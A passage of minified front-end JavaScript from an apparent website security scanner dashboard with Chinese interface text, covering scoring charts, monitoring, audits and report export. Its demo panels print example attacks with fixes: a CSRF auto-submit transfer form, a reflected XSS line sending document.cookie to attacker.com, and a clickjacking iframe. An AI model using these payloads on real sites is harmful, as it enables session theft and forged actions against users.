注入错误回显...","检查 SSRF / 路径穿越线索...","检查弱口令与限流策略...","检测 /.env 文件...","检测 /.git 目录...","检测 /admin 后台...","检测 /phpinfo.php...","检测 /.DS_Store...","识别 WAF 防火墙...","检测 Cloudflare...","检测 Nginx WAF...","检测 ModSecurity...","检查 CORS 跨域配置...","检测 Cookie 安全标志...","检查服务器信息泄露...","计算安全评分...","生成建议...","生成安全报告..."],xt=!1,He=[];function Kn(e){let t=document.getElementById("radar-chart-container");if(!t)return;let i=[{name:"加密传输",key:"https",score:0},{name:"安全响应头",key:"headers",score:0},{name:"信息隐藏",key:"info",score:0},{name:"Cookie安全",key:"cookie",score:0},{name:"访问控制",key:"cors",score:0}],r=e.is_https||!1,s=e.findings||[];i[0].score=r?20:0;let a=s.filter(function(m){return m.name.indexOf("缺少")===0&&m.severity==="high"}).length;i[1].score=Math.max(0,20-a*3);let o=s.some(function(m){return m.name.indexOf("信息泄露")>=0});i[2].score=o?10:20;let n=s.some(function(m){return m.name.indexOf("Cookie")>=0});i[3].score=n?10:20;let l=s.some(function(m){return m.name.indexOf("CORS")>=0});i[4].score=l?10:20;let u=150,h=150,c=110,p='<svg width="300" height="300" viewBox="0 0 300 300" style="display:block;max-width:100%">';for(let m=1;m<=5;m++){let f=c*m/5,y=[];for(let b=0;b<5;b++){let k=Math.PI*2*b/5-Math.PI/2;y.push(u+f*Math.cos(k)+","+(h+f*Math.sin(k)))}p+='<polygon points="'+y.join(" ")+'" fill="none" stroke="rgba(75,110,175,0.15)" stroke-width="1"/>'}for(let m=0;m<5;m++){let f=Math.PI*2*m/5-Math.PI/2,y=u+c*Math.cos(f),b=h+c*Math.sin(f);p+='<line x1="'+u+'" y1="'+h+'" x2="'+y+'" y2="'+b+'" stroke="rgba(75,110,175,0.2)" stroke-width="1"/>'}let v=[];for(let m=0;m<5;m++){let f=Math.PI*2*m/5-Math.PI/2,y=c*i[m].score/20;v.push(u+y*Math.cos(f)+","+(h+y*Math.sin(f)))}p+='<defs><radialGradient id="radarGrad"><stop offset="0%" stop-color="rgba(75,110,175,0.6)"/><stop offset="100%" stop-color="rgba(168,85,247,0.4)"/></radialGradient></defs>',p+='<polygon points="'+v.join(" ")+'" fill="url(#radarGrad)" stroke="#4b6eaf" stroke-width="2" style="filter:drop-shadow(0 0 8px rgba(75,110,175,0.5));transition:all 1s ease-out">',p+='<animate attributeName="opacity" from="0" to="1" dur="1s" fill="freeze"/>',p+="</polygon>";for(let m=0;m<5;m++){let f=Math.PI*2*m/5-Math.PI/2,y=c*i[m].score/20,b=u+y*Math.cos(f),k=h+y*Math.sin(f);p+='<circle cx="'+b+'" cy="'+k+'" r="4" fill="#4b6eaf" stroke="#bbbbbb" stroke-width="2"/>'}for(let m=0;m<5;m++){let f=Math.PI*2*m/5-Math.PI/2,y=u+(c+25)*Math.cos(f),b=h+(c+25)*Math.sin(f),k=Math.abs(Math.cos(f))<.2?"middle":Math.cos(f)>0?"start":"end";p+='<text x="'+y+'" y="'+b+'" text-anchor="'+k+'" font-size="12" font-weight="600" fill="var(--text-primary)" dominant-baseline="middle">'+i[m].name+"</text>",p+='<text x="'+y+'" y="'+(b+14)+'" text-anchor="'+k+'" font-size="11" font-weight="700" fill="#4b6eaf" dominant-baseline="middle">'+i[m].score+"/20</text>"}p+="</svg>",t.innerHTML=p}function na(e){let t=document.getElementById("attack-演示-result");t&&(t.innerHTML='<div style="background:#3c3f41;border:1px solid rgba(199,84,80,0.3);border-radius:2px;padding:14px;animation:fadeInUp 0.4s"><div style="display:flex;align-items:center;gap:8px;margin-bottom:10px"><span style="background:#dc2626;color:#fff;padding:3px 8px;border-radius:2px;font-size:11px;font-weight:700">风险示例</span><span style="font-weight:600;font-size:13px">CSRF 跨站请求伪造</span></div><div style="background:#1f2937;color:#73c990;padding:10px;border-radius:2px;font-family:monospace;font-size:12px;line-height:1.6;margin-bottom:10px"><div>// 攻击者构造的恶意页面</div><div>&lt;form action="'+w(e)+'/api/transfer" method="POST"&gt;</div><div>&nbsp;&nbsp;&lt;input name="to" value="attacker"&gt;</div><div>&nbsp;&nbsp;&lt;input name="amount" value="10000"&gt;</div><div>&lt;/form&gt;</div><div>&lt;script&gt;document.forms[0].submit();&lt;/script&gt;</div></div><div style="background:rgba(199,84,80,0.1);border-left:3px solid #c75450;padding:8px 10px;font-size:12px;color:#c75450;border-radius:2px;margin-bottom:10px"><strong>如果目标未设置 CSRF 令牌，受害者点击后资金会被转走。</strong></div><div style="background:rgba(115,201,144,0.1);border-left:3px solid #73c990;padding:8px 10px;font-size:12px;color:#73c990;border-radius:2px"><strong>修复：</strong>添加 <code style="background:#3c3f41;padding:1px 4px;border-radius:3px">SameSite=Strict</code> Cookie + CSRF 令牌 验证</div></div>')}function ra(e){let t=document.getElementById("attack-演示-result");t&&(t.innerHTML='<div style="background:#3c3f41;border:1px solid rgba(240,167,50,0.3);border-radius:2px;padding:14px;animation:fadeInUp 0.4s"><div style="display:flex;align-items:center;gap:8px;margin-bottom:10px"><span style="background:#ea580c;color:#fff;padding:3px 8px;border-radius:2px;font-size:11px;font-weight:700">风险示例</span><span style="font-weight:600;font-size:13px">XSS 反射型注入</span></div><div style="background:#1f2937;color:#73c990;padding:10px;border-radius:2px;font-family:monospace;font-size:12px;line-height:1.6;margin-bottom:10px"><div>// 攻击 URL</div><div>'+w(e)+`/search?q=&lt;script&gt;</div><div>&nbsp;&nbsp;fetch('//attacker.com/steal?c='+document.cookie)</div><div>&nbsp;&nbsp;&lt;/script&gt;</div><div>// 受害者的 Cookie 被发送到攻击者服务器</div></div><div style="background:rgba(240,167,50,0.1);border-left:3px solid #f0a732;padding:8px 10px;font-size:12px;color:#f0a732;border-radius:2px;margin-bottom:10px"><strong>如果目标没有 CSP 策略，恶意脚本会被浏览器执行。</strong></div><div style="background:rgba(115,201,144,0.1);border-left:3px solid #73c990;padding:8px 10px;font-size:12px;color:#73c990;border-radius:2px"><strong>修复：</strong>添加 <code style="background:#3c3f41;padding:1px 4px;border-radius:3px">Content-Security-Policy</code> 头 + 输入输出转义</div></div>`)}function sa(e){let t=document.getElementById("attack-演示-result");t&&(t.innerHTML='<div style="background:#3c3f41;border:1px solid rgba(168,85,247,0.3);border-radius:2px;padding:14px;animation:fadeInUp 0.4s"><div style="display:flex;align-items:center;gap:8px;margin-bottom:10px"><span style="background:#9333ea;color:#fff;padding:3px 8px;border-radius:2px;font-size:11px;font-weight:700">风险示例</span><span style="font-weight:600;font-size:13px">点击劫持</span></div><div style="background:#1f2937;color:#73c990;padding:10px;border-radius:2px;font-family:monospace;font-size:12px;line-height:1.6;margin-bottom:10px"><div>// 攻击者页面</div><div>&lt;iframe src="'+w(e)+'"</div><div>&nbsp;&nbsp;style="opacity:0.1;position:absolute;top:0;left:0;"&gt;</div><div>&lt;/iframe&gt;</div><div>&lt;button style="position:absolute;top:50px"&gt;点这里领奖&lt;/button&gt;</div></div><div style="background:rgba(168,85,247,0.1);border-left:3px solid #9333ea;padding:8px 10px;font-size:12px;color:#c084fc;border-radius:2px;margin-bottom:10px"><strong>用户以为点在"领奖"按钮，实际上在点击下层网站的"删除"按钮。</strong></div><div style="background:rgba(115,201,144,0.1);border-left:3px solid #73c990;padding:8px 10px;font-size:12px;color:#73c990;border-radius:2px"><strong>修复：</strong>添加 <code style="background:#3c3f41;padding:1px 4px;border-radius:3px">X-Frame-Options: DENY</code> 或 CSP frame-ancestors</div></div>')}function Yn(e){let t=document.querySelector(".score-ring .score-value");if(!t)return;e=parseInt(e,10),(isNaN(e)||e<0)&&(e=0),e>100&&(e=100),ht&&(clearInterval(ht),ht=null);let i=0,r=Math.max(1,Math.floor(e/50));ht=setInterval(function(){i+=r,i>=e&&(i=e,clearInterval(ht),ht=null),t.textContent=i},20)}function Xi(){try{return(function(){try{return JSON.parse(localStorage.getItem("vs_monitors")||"[]")}catch{return[]}})()}catch{return[]}}function Qn(e){try{(function(){try{localStorage.setItem("vs_monitors",JSON.stringify(e))}catch{}})()}catch{}}function aa(){let e=document.getElementById("monitor-url-input"),t=document.getElementById("monitor-freq-select"),i=e.value.trim(),r=t.value;if(!i){I("请输入 URL");return}/^https?:\/\//i.test(i)||(i="http://"+i);let s=Xi();if(s.some(function(n){return n.url===i})){I("该 URL 已在监控列表中");return}let o={url:i,freq:r,added_at:new Date().toISOString(),last_scan:"-",score:null};pe("/api/targets",{method:"POST",body:JSON.stringify({url:i,schedule:r})}).then(function(n){return n.json()}).then(function(n){n.id&&(o.id=n.id)}).catch(function(){}),s.push(o),Qn(s),e.value="",Vi(),I("监控目标已添加")}function oa(e){if(!confirm("确定要删除此监控目标吗？"))return;let t=Xi(),i=t[e];i&&i.id&&pe("/api/targets/"+i.id,{method:"DELETE"}).catch(function(){}),t.splice(e,1),Qn(t),Vi(),I("监控目标已删除")}function Vi(){let e=document.getElementById("monitor-target-list");if(!e)return;let t=Xi();if(t.length===0){e.innerHTML='<div class="monitor-empty">暂无监控目标，请添加需要定期扫描的网站</div>';return}let i={daily:"每天",weekly:"每周",none:"不扫描"},r="";t.forEach(function(s,a){let o=s.score!==null?s.score>=75?"var(--success)":s.score>=50?"var(--warning)":"var(--danger)":"var(--text-lighter)";r+='<div class="monitor-item">',r+='<div style="flex:1;min-width:0">',r+='<div class="monitor-item-url">'+w(s.url)+"</div>",r+='<div class="monitor-item-meta">'+i[s.freq]||s.freq+" &middot; 上次扫描: "+(s.last_scan||"-")+"</div>",r+="</div>",r+='<div class="monitor-item-score" style="color:'+o+'">'+(s.score!==null?s.score:"-")+"</div>",r+='<button class="monitor-item-del" onclick="removeMonitorTarget('+a+')"></button>',r+="</div>"}),e.innerHTML=r}function la(e){if(!ce){I("暂无扫描结果");return}let t=e||"pdf",i=t==="html"?"HTML":"PDF",r=t==="html"?"html":"pdf";I("正在生成 "+i+" 报告，请稍候...");function s(o){let n="/api/report/"+encodeURIComponent(o)+"?format="+t,l=da(ce.url,r);t==="html"?pe(n).then(function(u){if(!u.ok)throw new Error("报告生成失败（"+u.status+")");return u.text()}).then(function(u){let h=new Blob([u],{type:"text/html;charset=utf-8"}),c=URL.createObjectURL(h),p=document.createElement("a");p.href=c,p.download=l,document.body.appendChild(p),p.click(),document.body.removeChild(p),URL.revokeObjectURL(c),I("HTML 报告已下载："+l)}).catch(function(u){I("报告下载失败: "+u.message)}):pe(n).then(function(u){if(!u.ok)throw new Error("PDF 生成失败（"+u.status+")");return u.blob()}).then(function(u){let h=URL.createObjectURL(u),c=document.createElement("a");c.href=h,c.download=l,document.body.appendChild(c),c.click(),document.body.removeChild(c),URL.revokeObjectURL(h),I("PDF 报告已下载："+l)}).catch(function(u){I("PDF 下载失败: "+u.message)})}let a=ce.scan_id;!a||isNaN(Number(a))?pe("/api/history?limit=1").then(function(o){return o.json()}).then(function(o){let n=((o.data||o).history||[])[0];n&&n.id?s(n.id):I("当前结果暂不支持下载")}).catch(function(o){I("获取扫描记录失败: "+o.message)}):s(a)}function da(e,t){return"security-report-"+((ut(e||"report")||"report").replace(/[^a-zA-Z0-9._-]+/g,"-").replace(/^-+|-+$/g,"")||"report")+"."+t}function ca(){let e=document.getElementById("report-dropdown");e&&(e.classList.toggle("show"),e.classList.contains("show")&&setTimeout(function(){document.addEventListener("click",er)},0))}function er(e){let t=document.querySelector(".report-download-dropdown"),i=document.getElementById("report-dropdown");t&&!t.contains(e.target)&&i&&(i.classList.remove("show"),document.removeEventListener("click",er))}function pa(){try{return localStorage.getItem("vs_home_onboarding_seen")!=="1"}catch{return!0}}function ua(){try{localStorage.setItem("vs_home_onboarding_seen","1")}catch{}let e=document.getElementById("home-onboarding-banner");e&&(e.style.display="none")}function fa(){let e=document.getElementById("home-onboarding-banner");e&&(pa()?e.style.display="block":e.style.display="none")}function tr(){let e=document.getElementById("scan-credits-hint"),t=document.getElementById("scan-credits-value");if(!(!e||!t)){if(!me()){e.style.display="none";return}e.style.display="block",pe("/api/me/credits").then(function(i){return i.json()}).then(function(i){let r=i&&i.data&&typeof i.data.credits=="number"?i.data.credits:i&&typeof i.credits=="number"?i.credits:null;t.textContent=r===null?"--":String(r)}).catch(function(){t.textContent="--"})}}function ga(){let e=document.getElementById("dashboard-overview");if(!me()){e&&(e.style.display="none");return}e&&(e.style.display="grid"),fa(),tr(),pe("/api/dashboard").then(function(t){return t.json()}).then(function(t){let i=document.getElementById("home-stat-scan-count"),r=document.getElementById("home-stat-high-risk"),s=document.getElementById("home-stat-fixed-count"),a=document.getElementById("home-stat-score");i&&(i.textContent=t.total_scans||0),r&&(r.textContent=t.high_risk_count||0),s&&(s.textContent=t.fixed_count||0),a&&t.recent_scans&&t.recent_scans.length>0?a.textContent=t.recent_scans[0].score||"-":a&&(a.textContent="-")}).catch(function(){}),nr(),loadTrendChart(30)}let Si=!1,ci=null;function ir(){let e=document.getElementById("audit-url");if(e&&e.value)return e.value.trim();if(ce&&ce.url)return String(ce.url).trim();let t=document.getElementById("scan-url");return t&&t.value?t.value.trim():""}function va(){let e=document.getElementById("audit-url");if(!e)return;let t=ir();if(!t){I("当前没有可用的网址，请先在扫描页输入网址","warn");return}e.value=t,I("已填入当前网址","success")}function bn(e,t){let i=w(e.name||e.title||"审计项 "+(t+1)),r=String(e.severity||"info").toLowerCase(),s=w(e.summary||e.description||""),a=r==="critical"||r==="high"?"#c75450":r==="medium"?"#f0a732":"#73c990",o=r==="critical"?"严重":r==="high"?"高危":r==="medium"?"中危":r==="low"?"低危":"信息",n=e.confidence||"low",l="";return e.evidence&&typeof e.evidence=="object"?l=Li(e.evidence):e.evidence_text?l='<div style="margin-top:10px;font-size:12px;color:var(--text-secondary)">'+w(e.evidence_text)+"</div>":e.evidence_html&&(l='<div style="margin-top:10px">'+e.evidence_html+"</div>"),'<div style="padding:14px 16px;border:1px solid var(--border);border-radius:2px;background:var(--bg);margin-bottom:10px"><div style="display:flex;justify-content:space-between;gap:12px;align-items:flex-start;margin-bottom:8px"><div style="font-weight:700;color:var(--text)">'+i+'</div><span style="flex:0 0 auto;padding:2px 8px;border-radius:2px;background:'+a+"20;color:"+a+';font-size:12px;font-weight:700">'+o+'</span><span style="flex:0 0 auto;padding:2px 8px;border-radius:2px;background:rgba(75,110,175,0.12);color:#4b6eaf;font-size:12px;font-weight:700">置信度 '+n+"</span></div>"+(s?'<div style="font-size:13px;line-height:1.7;color:var(--text-secondary)">'+s+"</div>":"")+l+"</div>"}async function ha(){if(Si)return;let e=document.getElementById("audit-url"),t=document.getElementById("audit-status"),i=document.getElementById("audit-result"),r=document.getElementById("audit-run-btn"),s=document.getElementById("audit-auth-check"),a=ir();if(!a){I("请输入要审计的网址","warn"),e&&e.focus();return}if(s&&!s.checked){I("请先确认已获得授权","warn");return}Si=!0,r&&(r.disabled=!0,r.textContent="审计中..."),t&&(t.textContent="正在审计 "+a+"，请稍候..."),i&&(i.innerHTML='<div style="text-align:center;padding:24px 16px;color:var(--text-secondary)">正在分析源码泄露、敏感文件与上线前基础风险...</div>');try{let o=await Yr({url:a,depth:"standard",authorized:!0}),n=Array.isArray(o.findings)?o.findings:[],l=ta(n),u=ia(l),h=l.filter(function(x){return x.confidence!=="low"}),c=l.filter(function(x){return x.confidence==="low"}),p=n.length,v=typeof o.score=="number"?o.score:o.score||"-",m=o.risk_level||o.risk||"未知",f=h.length>0?"发现 "+h.length+" 个较可信源码/上线相关问题":l.length>0?"发现少量建议复核项，优先人工确认":"未发现明显源码泄露迹象",y=h.slice(0,5).map(bn).join(""),b=hn().map(function(x){return'<span style="display:inline-block;margin:0 8px 8px 0;padding:3px 10px;border-radius:2px;background:rgba(75,110,175,0.12);color:#4b6eaf;font-size:12px">'+w(x)+"</span>"}).join(""),k=l.length===0?'<div style="padding:14px 16px;border:1px solid rgba(115,201,144,0.25);border-radius:2px;background:rgba(115,201,144,0.08);color:var(--text-secondary);line-height:1.7">当前扫描没有发现明显的源码泄露或上线前暴露项。建议在修复后再复测一次，并继续关注强登录态、重定向和 WAF 干扰场景。</div>':"";ci={url:a,time:new Date().toISOString(),risk:m,score:v,total:p,headline:f,findings:l,trustedFindings:h,reviewFindings:c,rawFindings:n,coverage:[...hn()]},i&&(i.innerHTML='<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(160px,1fr));gap:10px;margin-bottom:14px"><div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">审计目标</div><div style="margin-top:6px;font-weight:700;word-break:break-all">'+w(a)+'</div></div><div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">风险等级</div><div style="margin-top:6px;font-weight:700">'+w(m)+'</div></div><div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">安全评分</div><div style="margin-top:6px;font-weight:700">'+w(String(v))+'</div></div><div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">问题总数</div><div style="margin-top:6px;font-weight:700">'+p+'</div></div></div><div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:10px;margin-bottom:14px"><div style="padding:10px 12px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">高置信度</div><div style="margin-top:4px;font-weight:700">'+u.high+'</div></div><div style="padding:10px 12px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">中置信度</div><div style="margin-top:4px;font-weight:700">'+u.medium+'</div></div><div style="padding:10px 12px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">低置信度</div><div style="margin-top:4px;font-weight:700">'+u.low+'</div></div></div><div style="margin-bottom:14px"><div style="font-size:15px;font-weight:700;margin-bottom:8px">审计结论</div><div style="line-height:1.8;color:var(--text-secondary)">'+f+'</div></div><div style="margin-bottom:14px"><div style="font-size:13px;font-weight:700;margin-bottom:8px;color:var(--text)">覆盖范围</div>'+b+"</div>"+k+(y?'<div style="margin-top:14px"><div style="font-size:13px;font-weight:700;margin-bottom:8px;color:var(--text)">可信命中项</div>'+y+"</div>":"")+(c.length?'<div style="margin-top:14px"><div style="font-size:13px;font-weight:700;margin-bottom:8px;color:var(--text)">需复核项</div>'+c.slice(0,3).map(bn).join("")+"</div>":"")),t&&(t.textContent=h.length>0?"审计完成，已发现可信项。":l.length>0?"审计完成，发现少量建议复核项，优先人工确认。":"审计完成，未发现明显源码泄露迹象。"),I("审计完成","success")}catch(o){let n=kt(o);ci=null,t&&(t.textContent="审计失败："+n),i&&(i.innerHTML='<div style="padding:14px 16px;border:1px solid rgba(199,84,80,0.25);border-radius:2px;background:rgba(199,84,80,0.08);color:var(--text-secondary)">'+w(n)+"</div>"),I("审计失败："+n,"error")}finally{Si=!1,r&&(r.disabled=!(s&&s.checked),r.textContent="开始审计")}}function ma(){if(!ci){I("请先完成一次审计","warn");return}let e=ci,t=document.querySelector('#page-audit .card button[onclick="downloadAuditReport()"]');t&&(t.disabled=!0,t.textContent="导出中..."),pe("/api/report/audit",{method:"POST",body:JSON.stringify({url:e.url,time:e.time,risk:e.risk,risk_level:e.risk,score:e.score,total:e.total,headline:e.headline,findings:e.findings||[],summary:{critical:(e.findings||[]).filter(function(i){return String(i.severity||"").toLowerCase()==="critical"}).length,high:(e.findings||[]).filter(function(i){return String(i.severity||"").toLowerCase()==="high"}).length,medium:(e.findings||[]).filter(function(i){return String(i.severity||"").toLowerCase()==="medium"}).length,low:(e.findings||[]).filter(function(i){return String(i.severity||"").toLowerCase()==="low"}).length,info:(e.findings||[]).filter(function(i){return!String(i.severity||"").toLowerCase()||String(i.severity||"").toLowerCase()==="info"}).length,total:e.total||(e.findings||[]).length},coverage:e.coverage||[],confidence_counts:e.confidenceCounts||{high:0,medium:0,low:0}})}).then(function(i){return i.ok?i.blob().then(function(r){let s=URL.createObjectURL(r),a=document.createElement("a");a.href=s,a.download="vuln-sentinel-audit-report.pdf",document.body.appendChild(a),a.click(),document.body.removeChild(a),URL.revokeObjectURL(s),I("审计 PDF 已下载")}):i.text().then(function(r){throw new Error(r||"HTTP "+i.status)})}).catch(function(i){I("导出失败："+kt(i),"error")}).finally(function(){t&&(t.disabled=!1,t.textContent="导出审计报告")})}function nr(){let e=document.getElementById("trend-panel");!me()||!e||(e.style.display="block",pe("/api/trend?limit=30").then(function(t){return t.json()}).then(function(t){let i=t.summary||{},r=t.series||{},s=t.urls||[],a=document.getElementById("trend-summary");if(a){let l=[];i.total_scans>0&&(l.push('<span style="font-size:12px;padding:3px 10px;border-radius:2px;background:rgba(75,110,175,0.12);color:#4b6eaf;font-weight:600">平均 '+i.avg_score+" 分</span>"),i.improved?l.push('<span style="font-size:12px;padding:3px 10px;border-radius:2px;background:rgba(115,201,144,0.12);color:#73c990;font-weight:600"> 评分上升中</span>'):i.total_scans>1&&l.push('<span style="font-size:12px;padding:3px 10px;border-radius:2px;background:rgba(199,84,80,0.12);color:#c75450;font-weight:600"> 评分下降中</span>')),a.innerHTML=l.join("")}let o=document.getElementById("trend-empty"),n=document.getElementById("trend-canvas");if(i.total_scans===0){o&&(o.style.display="flex"),n&&(n.style.display="none");return}o&&(o.style.display="none"),n&&(n.style.display="block"),rr(r,s)}).catch(function(){}))}function rr(e,t){let i=document.getElementById("trend-canvas");if(!i)return;let r=i.getContext("2d"),s=window.devicePixelRatio||1,a=i.parentElement.getBoundingClientRect();i.width=a.width*s,i.height=a.height*s,r.scale(s,s);let o=a.width,n=a.height,l=["#4b6eaf","#73c990","#f0a732","#c75450","#c75450","#4b6eaf","#4b6eaf"],u=[],h=[];for(let C=0;C<t.length;C++){let R=t[C],O=e[R]||[];if(O.length===0)continue;let j=O.map(function(P){return P.score});h=h.concat(j),u.push({url:R,points:O,color:l[C%l.length]})}if(u.length===0||h.length===0)return;let c={top:20,right:20,bottom:30,left:45},p=o-c.left-c.right,v=n-c.top-c.bottom,m=Math.max(Math.min.apply(null,h)-5,0),f=Math.min(Math.max.apply(null,h)+5,100),y=f-m||1;r.clearRect(0,0,o,n),r.strokeStyle="rgba(255,255,255,0.06)",r.lineWidth=1;let b=5;for(let C=0;C<=b;C++){let R=c.top+C/b*v;r.beginPath(),r.moveTo(c.left,R),r.lineTo(o-c.right,R),r.stroke();let O=Math.round(f-C/b*y);r.fillStyle="rgba(255,255,255,0.4)",r.font="10px sans-serif",r.textAlign="right",r.fillText(O,c.left-8,R+3)}let k=c.top+(f-90)/y*v,x=c.top+(f-70)/y*v;r.fillStyle="rgba(115,201,144,0.05)",r.fillRect(c.left,k,p,c.top-k+v),r.fillStyle="rgba(240,167,50,0.05)",r.fillRect(c.left,x,p,k-x);for(let C=0;C<u.length;C++){let R=u[C],O=R.points,j=O.length;if(j<1)continue;let P=[];for(let H=0;H<j;H++)P.push(c.left+(j>1?H/(j-1)*p:p/2));r.beginPath();for(let H=0;H<j;H++){let K=P[H],E=c.top+(f-O[H].score)/y*v;H===0?r.moveTo(K,E):r.lineTo(K,E)}r.lineTo(P[j-1],c.top+v),r.lineTo(P[0],c.top+v),r.closePath(),r.fillStyle=R.color+"15",r.fill(),r.beginPath(),r.strokeStyle=R.color,r.lineWidth=2.5,r.lineJoin="round",r.lineCap="round";for(let H=0;H<j;H++){let K=P[H],E=c.top+(f-O[H].score)/y*v;H===0?r.moveTo(K,E):r.lineTo(K,E)}r.stroke();for(let H=0;H<j;H++){let K=P[H],E=c.top+(f-O[H].score)/y*v;r.beginPath(),r.arc(K,E,4,0,Math.PI*2),r.fillStyle=R.color,r.fill(),r.beginPath(),r.arc(K,E,2,0,Math.PI*2),r.fillStyle="#fff",r.fill()}if(j>0){let H=P[j-1],K=c.top+(f-O[j-1].score)/y*v;r.beginPath(),r.arc(H,K,6,0,Math.PI*2),r.fillStyle=R.color+"40",r.fill(),r.beginPath(),r.arc(H,K,3.5,0,Math.PI*2),r.fillStyle=R.color,r.fill()}}let z=document.getElementById("trend-legend");if(z){let C="";for(let R=0;R<u.length;R++){let O=ut(u[R].url);C+='<div style="display:flex;align-items:center;gap:5px;font-size:12px">',C+='<div style="width:10px;height:3px;border-radius:2px;background:'+u[R].color+'"></div>',C+='<span style="color:var(--text-secondary)">'+w(O)+"</span>",C+="</div>"}z.innerHTML=C}}async function ba(){let e=document.getElementById("public-report-host"),t=document.getElementById("public-report-refresh"),i=e&&e.value||"https://example.com";t&&(t.disabled=!0,t.textContent="扫描中…");let r=document.getElementById("public-report-content");r&&(r.innerHTML='<div style="height:120px;border-radius:2px;margin-top:12px;background:#3c3f41;border:1px solid #555555;display:flex;align-items:center;justify-content:center;color:#808080;font-size:13px">扫描中…</div>');try{let s=await pe("/api/public-演示-scan",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({url:i})}),a=await s.json();s.ok&&a.success?(window._lastScanId=a.scan_id||a.scanId||null,window._lastScanResult=a,ya(a)):r&&(r.innerHTML='<div style="padding:14px;color:#c75450;font-size:13px">错误：'+w(kt(Je(a)))+"</div>")}catch(s){r&&(r.innerHTML='<div style="padding:14px;color:#c75450;font-size:13px">错误：'+w(kt(s))+"</div>")}finally{t&&(t.disabled=!1,t.textContent="重新扫描")}}function ya(e){let t=document.getElementById("public-report-content");if(!t)return;let i=e.score||0,r=i>=80?"#73c990":i>=50?"#f0a732":"#c75450",s="#3c3f41",a=e.findings||[],o=e.summary||{high:0,medium:0,low:0},n=[];o.high&&n.push(o.high+" 高风险"),o.medium&&n.push(o.medium+" 中风险"),o.low&&n.push(o.low+" 低风险");let l=e.waf||[],u=l.length?l.map(function(y){return y.name}).join("、"):"未检测到 WAF",h=e.raw_headers||{},c=Object.keys(h),p=[];["strict-transport-security","content-security-policy","x-frame-options","x-content-type-options"].forEach(function(y){c.some(function(b){return b.toLowerCase()===y})||p.push(y)});let v=e.sensitive_paths||[],m="";v.length>0?m=v.slice(0,5).map(function(y){let b=y.exposed?"暴露":"安全";return'<div style="display:flex;align-items:center;justify-content:space-between;padding:4px 8px;font-size:12px;border-bottom:1px solid var(--border)"><code style="color:#a5b4fc">/'+y.path+"</code><span>"+b+"</span></div>"}).join(""):m='<div style="font-size:12px;color:var(--text-secondary);padding:4px">已扫描 '+(e.sensitive_checked||0)+" 个常见敏感路径，未发现暴露</div>";let f="";if(f+='<div style="background:'+s+";border:1px solid #555555;border-left:3px solid "+r+';border-radius:2px;padding:14px;margin-top:12px;display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:10px">',f+='<div><div style="font-size:13px;color:var(--text-secondary)">实时扫描结果</div>',e.note&&(f+='<div style="font-size:12px;color:#f0a732;margin-top:2px">'+w(e.note)+"</div>"),f+='<div style="font-size:14px;font-weight:600;margin-top:2px">'+e.final_url+"</div>",f+='<div style="font-size:12px;color:var(--text-secondary);margin-top:2px">HTTPS: '+(e.is_https?"是":"否")+" · WAF: "+u+' · 风险等级: <strong style="color:'+r+'">'+(e.risk_level||"未知")+"</strong></div></div>",f+='<div style="text-align:right"><div style="font-size:32px;font-weight:700;color:'+r+'">'+i+"</div>",f+='<div style="font-size:12px;color:var(--text-secondary)">/ 100 分</div></div>',f+="</div>",e.is_cached&&(f+='<div style="background:#313335;border:1px solid #555555;border-radius:2px;padding:8px 12px;margin-top:8px;font-size:12px;color:#f0a732">'+w(e.note||"当前展示缓存扫描数据")+"</div>"),f+='<div style="display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-top:10px">',f+='<div style="background:var(--bg);border:1px solid var(--border);border-radius:2px;padding:8px;text-align:center"><div style="font-size:18px;font-weight:700;color:#c75450">'+o.high+'</div><div style="font-size:12px;color:var(--text-secondary)">高风险</div></div>',f+='<div style="background:var(--bg);border:1px solid var(--border);border-radius:2px;padding:8px;text-align:center"><div style="font-size:18px;font-weight:700;color:#f0a732">'+o.medium+'</div><div style="font-size:12px;color:var(--text-secondary)">中风险</div></div>',f+='<div style="background:var(--bg);border:1px solid var(--border);border-radius:2px;padding:8px;text-align:center"><div style="font-size:18px;font-weight:700;color:#4b6eaf">'+o.low+'</div><div style="font-size:12px;color:var(--text-secondary)">低风险</div></div>',f+="</div>",f+='<details style="margin-top:12px"><summary style="cursor:pointer;font-size:13px;font-weight:600;padding:6px;background:var(--bg);border-radius:2px">真实证据 1：服务器实际响应头（点击展开）</summary>',f+='<div style="margin-top:6px;background:#0f172a;color:#e2e8f0;border-radius:2px;padding:10px;font-family:monospace;font-size:12px;max-height:200px;overflow-y:auto" class="response-headers-list">',c.slice(0,15).forEach(function(y){let b=String(h[y]);f+='<div class="response-header-row"><span style="color:#a5b4fc" class="response-header-name">'+y+'</span>: <span class="response-header-value">'+w(b)+"</span></div>"}),c.length>15&&(f+='<div style="color:#64748b;margin-top:4px">... 还有 '+(c.length-15)+" 个</div>"),f+="</div></details>",f+='<details style="margin-top:8px" open><summary style="cursor:pointer;font-size:13px;font-weight:600;padding:6px;background:var(--bg);border-radius:2px">真实证据 2：缺失关键安全头（'+p.length+" 个）</summary>",p.length===0?f+='<div style="margin-top:6px;padding:8px;font-size:12px;color:#73c990">关键安全头已全部配置</div>':(f+='<div style="margin-top:6px;padding:8px;font-size:12px">',p.forEach(function(y){f+="缺失: "+y+"<br>"}),f+="</div>"),f+="</details>",f+='<details style="margin-top:8px"><summary style="cursor:pointer;font-size:13px;font-weight:600;padding:6px;background:var(--bg);border-radius:2px">真实证据 3：敏感文件探测</summary>',f+='<div style="margin-top:6px">'+m+"</div></details>",a.length>0&&(f+='<details style="margin-top:8px" open><summary 